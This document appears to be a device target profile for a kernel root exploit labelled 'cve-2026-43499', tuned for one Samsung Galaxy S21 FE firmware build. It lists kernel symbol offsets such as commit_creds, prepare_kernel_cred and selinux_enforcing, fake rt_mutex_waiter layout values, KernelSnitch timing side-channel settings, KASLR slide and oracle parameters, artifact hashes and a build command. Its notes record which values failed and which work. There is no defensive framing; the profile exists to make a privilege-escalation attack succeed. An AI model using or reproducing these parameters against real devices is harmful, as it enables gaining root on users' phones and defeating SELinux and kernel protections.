# Samsung SM-G990B2 (Galaxy S21 FE 5G) - Profile G990B2XXSKIZH2

**Device:** SM-G990B2 (Galaxy S21 FE 5G, Snapdragon 888 / SM8350)
**Firmware:** G990B2XXSKIZH2
**Android:** 16 (BP2A.250605.031.A3)
**Kernel:** Linux 5.4.289-qgki-32192773-abG990B2XXSKIZH2 (Qualcomm SM8350 / QGKI)
**Build date:** Tue Aug 25 17:19:11 KST 2026
**Compiler:** Android clang 11.0.2 (r383902b1), LLD 11.0.2

## Kernel Virtual Layout (5.4 QGKI, SM8350)

```
KIMAGE_TEXT_BASE = 0xffffffc010080000 (_text symbol)
P0_PAGE_OFFSET   = 0xffffff8000000000
P0_PHYS_OFFSET   = 0x80000000
P0_KERNEL_PHYS_LOAD = 0x80080000
```

Relocations: 135704 entries verified
kallsyms: 191377 symbols

## Profile Offsets (relative to KIMAGE_TEXT_BASE)

| Symbol | Offset | Absolute Address | Notes |
|--------|--------|------------------|-------|
| `init_task` | `0x02ce1e80` | `0xffffffc012d61e80` | |
| `prepare_kernel_cred` | `0x002e4c50` | `0xffffffc010364c50` | |
| `commit_creds` | `0x002e48d0` | `0xffffffc0103648d0` | |
| `override_creds` | `0x002e5750` | `0xffffffc010365750` | |
| `root_task_group` | `0x03222448` | `0xffffffc0132a2448` | |
| `selinux_enforcing` | `0x033c9414` | `0xffffffc013449414` | |
| `kmalloc_caches` | `0x02580e98` | `0xffffffc012600e98` | |
| `anon_pipe_buf_ops` | `0x0241c538` | `0xffffffc01249c538` | |
| `system_unbound_wq` | `0x02befa48` | `0xffffffc012c6fa48` | |
| `call_usermodehelper_exec_work` (CFI jt) | `0x01743970` | `0xffffffc0117c3970` | CFI jump table |
| `ashmem_fops` | `0x023f3c60` | `0xffffffc012473c60` | |
| `ashmem_misc` | `0x02c729c8` | `0xffffffc012cf29c8` | |
| `configfs_read_file` (iter) | `0x0058c948` | `0xffffffc01060c948` | body |
| `configfs_read_file` (CFI jt) | `0x01735b54` | `0xffffffc0117b5b54` | CFI jump table |
| `configfs_write_bin_file` | `0x0058ca70` | `0xffffffc01060ca70` | |
| `generic_file_splice_read` | `0x003337a0` | `0xffffffc0103b37a0` | |
| `noop_llseek` | `0x002a26d0` | `0xffffffc0103226d0` | |

## Struct Layout Notes (5.4 QGKI)

- **LEGACY rt_mutex_waiter**: two rb_node, no ww_ctx, no savestate
- `FAKE_WAITER_LAYOUT_SIZE = 0x50` (80 bytes)
- `FAKE_WAITER_PRIO_OFF = 0x40`
- `KMALLOC_CGROUP_TYPE = 1` (CONFIG_MEMCG_KMEM=y → 3 cache types)
- `CONFIG_CONFIGFS_FS=y`, `CONFIG_ASHMEM=y`, `CONFIG_FUTEX_PI=y`
- `CONFIG_DEBUG_FS not set` → no tracefs slide
- No ARM64 MTE (Snapdragon 888 SM8350)
- `CONFIG_RANDOMIZE_BASE=y` (KASLR enabled, 32 candidate slides)

## Exploit Parameters (APP_PAYLOAD)

| Parameter | Value | Description |
|-----------|-------|-------------|
| `MM_STRUCT_SZ` | 960 | `struct mm_struct` size |
| `MM_ORDER` | 3 | slab order for mm_struct |
| `KSNITCH_COLLISIONS` | 5 | KernelSnitch collision threshold |
| `KERNELSNITCH_FUTEX_HASH_SIZE` | 0x800 | |
| `KERNELSNITCH_COLLISION_CONFIRMATIONS` | 3 | |
| `KERNELSNITCH_THRESHOLD_MULT` | 6 | |
| `FAKE_WAITER_PRIO` | 130 | |
| `PSELECT_ENTER_DELAY_USEC` | 50000 | |
| `BUILD_VARIANT_LABEL` | `r9q2-G990B2XXSKIZH2-app-configfs-pipe-root` | |
| `APP_ACCEPT_SCHED_TRIGGER` | 1 | |
| `APP_PHYS_P0_ORACLE` | 1 | |
| `APP_P0_REFRESH_ORACLE_EACH_FRESH_PAGE` | 1 | |
| `APP_SLIDE_FRESH_PAGE_ATTEMPTS` | 16 | Increased from 8 |
| `APP_SLIDE_KERNEL_PAGE_SEARCH_BATCHES` | 32 | Increased from 16 |
| `APP_CLOSED_FOPS_ROUTE` | 1 | |
| `APP_CONTROLLED_MM_GROUP_RECLAIM` | 1 | |
| `APP_FOPS_ROUTE_COARSE_DELAY_USEC` | 50000 | |
| `APP_FOPS_ROUTE_FINE_DELAY_TICKS` | 0 | |
| `APP_FOPS_BEFORE_PIPE` | 1 | |
| `APP_EXACT_PIPE_BUFFER_ONLY` | 1 | |
| `APP_PRODUCTION_STACK_PI_RIGHT_ONLY` | 1 | |
| `APP_ROOT_REF_HOLDER_REQUIRED` | 0 | |
| `DEFAULT_EXPLOIT_ATTEMPTS` | 24 | Match preload supervisor |

## Kernel Virtual Memory Ranges

| Range | Value |
|-------|-------|
| `KERNELSNITCH_IDENTITY_START` | `0xffffff8000000000` |
| `KERNELSNITCH_IDENTITY_END` | `0xffffff9000000000` |
| `DIRECT_MAP_BASE` | `0xffffff8000000000` |
| `DIRECT_MAP_END` | `0xffffff9000000000` |
| `VMEMMAP_START` | `0xfffffffe00000000` |
| `MM_DMA32_ALIAS_START` | `0xffffff8000000000` |
| `MM_DMA32_ALIAS_END` | `0xffffff8080000000` |
| `MM_NORMAL_ALIAS_START` | `0xffffff8080000000` |
| `MM_NORMAL_ALIAS_END` | `0xffffff9000000000` |

## SKB / Slide Parameters

| Parameter | Value |
|-----------|-------|
| `SKB_DATA_DELTA` | `-0xe80` |
| `SKB_SEND_SIZE` | `0x8e80` |
| `SKB_RECLAIM_SENDS` | 192 |
| `APP_SLIDE_RECLAIM_SENDS` | 192 |
| `APP_SLIDE_RECLAIM_SNDBUF` | 16777216 (16 MB) |
| `PIPE_MAX_ATTEMPTS` | 20 |
| `SLIDE_FAKE_WAITER_PRIO` | 0 |
| `SLIDE_WAITER_WAKE_STATE` | 0 |
| `SLIDE_LOCK_OWNER_VALUE` | 0 |
| `SLIDE_BANK_LOCK_OWNER_TASK` | 1 |
| `SLIDE_PSELECT_WORD_SHIFT` | 0 |
| `SLIDE_WAIT_NSEC` | 2000000000 |
| `SLIDE_REQUEUE_ARM_USEC` | 20000 |
| `SLIDE_USE_FAKE_TASK` | 1 |
| `APP_REQUIRE_FRESH_P0_SESSION` | 1 |
| `SLIDE_SYNC_PSELECT_SYSCALL` | 1 |
| `SLIDE_GUARD_PSELECT_SYSCALL` | 1 |
| `SLIDE_PSELECT_READY_TIMEOUT_USEC` | 20000 |
| `SLIDE_PSELECT_RECHECK_TIMEOUT_USEC` | 20000 |
| `SLIDE_PSELECT_WCHAN_CONFIRMATIONS` | 3 |

## Legacy rt_mutex_waiter

| Parameter | Value |
|-----------|-------|
| `LEGACY_RT_MUTEX_WAITER` | 1 |
| `COMPACT_RT_MUTEX_WAITER` | 0 |
| `SLIDE_RB_PARENT_TYPE_RESTORE` | 1 |

## P0 Oracle (ConfigFS-only, no tracefs)

| Parameter | Value |
|-----------|-------|
| `SLIDE_TRACEFS_EVENT_ID` | 109 |
| `SLIDE_TRACEFS_WORKER_CALLER_OFF` | `0x002a5ccc` |
| `SLIDE_BANK_SLOTS` | 4 |
| `SLIDE_BANK_TASK_OFF` | `0x1000` |
| `SLIDE_BANK_TASK_STRIDE` | `0x1c0` |
| `SLIDE_BANK_LOCK_OFF` | `0x5200` |
| `SLIDE_BANK_SLOT_STRIDE` | `0x100` |
| `SLIDE_BANK_WAITER_OFF` | `0x40` |
| `P0_ORACLE_GATE_SLOT` | 0 |
| `P0_ORACLE_PROBE_SLOT` | 1 |
| `P0_ORACLE_GATE_RESTORE_SLOT` | 2 |
| `P0_ORACLE_PROBE_RESTORE_SLOT` | 3 |
| `P0_ORACLE_GATE_PAGE_OFF` | `0x0e80` |
| `P0_ORACLE_GATE_OBJECT_INDEX` | 1 |
| `P0_ORACLE_PROBE_OFFSET` | `0x1f0000` |
| `SLIDE_MAX_ATTEMPTS` | 32 |

## KernelSnitch / Controlled Leak Timing

| Parameter | Value |
|-----------|-------|
| `APPENDED_FUTEXES` | 4096 |
| `REPEAT_MEASUREMENT` | 128 |
| `AVERAGE` | 8 |
| `CONTROLLED_LEAK_REPEAT` | 24 (increased from 10) |
| `CONTROLLED_LEAK_AVERAGE` | 8 (increased from 4) |
| `KERNELSNITCH_BASELINE_SAMPLES` | 16 |
| `KERNELSNITCH_BASELINE_QUANTILE` | 1 |
| `S918_PAGE_SCAN_MAX` | 256 |
| `ROUTE_WAIT_SECONDS` | 8 |

## P0 Fingerprint Header

```
targets/r9q2-G990B2XXSKIZH2/p0_fingerprint.h
```

## Build Fingerprint

```
samsung/r9q2xeea/r9q:16/BP2A.250605.031.A3/G990B2XXSKIZH2:user/release-keys
```

## Known Working Offsets (from vmlinux.nm)

All `_OFF` values are relative to `KIMAGE_TEXT_BASE = 0xffffffc010080000`.

```
init_task                    = 0x02ce1e80
selinux_enforcing            = 0x033c9414
root_task_group              = 0x03222448
kmalloc_caches               = 0x02580e98
ashmem_misc_fops             = 0x02c729c8
ashmem_fops                  = 0x023f3c60
anon_pipe_buf_ops            = 0x0241c538
system_unbound_wq            = 0x02befa48
call_usermodehelper_exec_work (CFI jt) = 0x01743970
configfs_read_file (body)    = 0x0058c948
configfs_read_file (CFI jt)  = 0x01735b54
```

## Build Artifacts

| Artifact | SHA256 | Size |
|----------|--------|------|
| `cve-2026-43499-app.so` | `8db7295fe1198d2e0822e5b713108892772ce8b4dc42bdbec376c2c0b13edf98` | 135888 |
| `cve-2026-43499-root` | `f5ddb13bbf6793b0c29436c9ebb48042db88cf2f767804e982e488a1da9902e1` | 27872 |

## Build Command

```bash
make TARGET=r9q2-G990B2XXSKIZH2 ANDROID_NDK_HOME=/path/to/ndk API=35
```

## Notes

- Profile derived from G990BXXSLIZH2 (working) with single-letter build ID difference (L→K)
- CFI jump tables used for all indirect calls via function pointers
- Legacy rt_mutex_waiter layout confirmed for 5.4 QGKI
- No tracefs available → configfs-only P0 oracle
- `P0_ORACLE_GATE_PAGE_OFF = 0x0e80` matches LIZH2 working value; earlier attempts with `0x1e80`, `0x1e00` failed oracle hits
- `CONTROLLED_LEAK_REPEAT` increased to 24 for reliability on IZH2
- `APP_SLIDE_FRESH_PAGE_ATTEMPTS` doubled to 16 for better fresh page discovery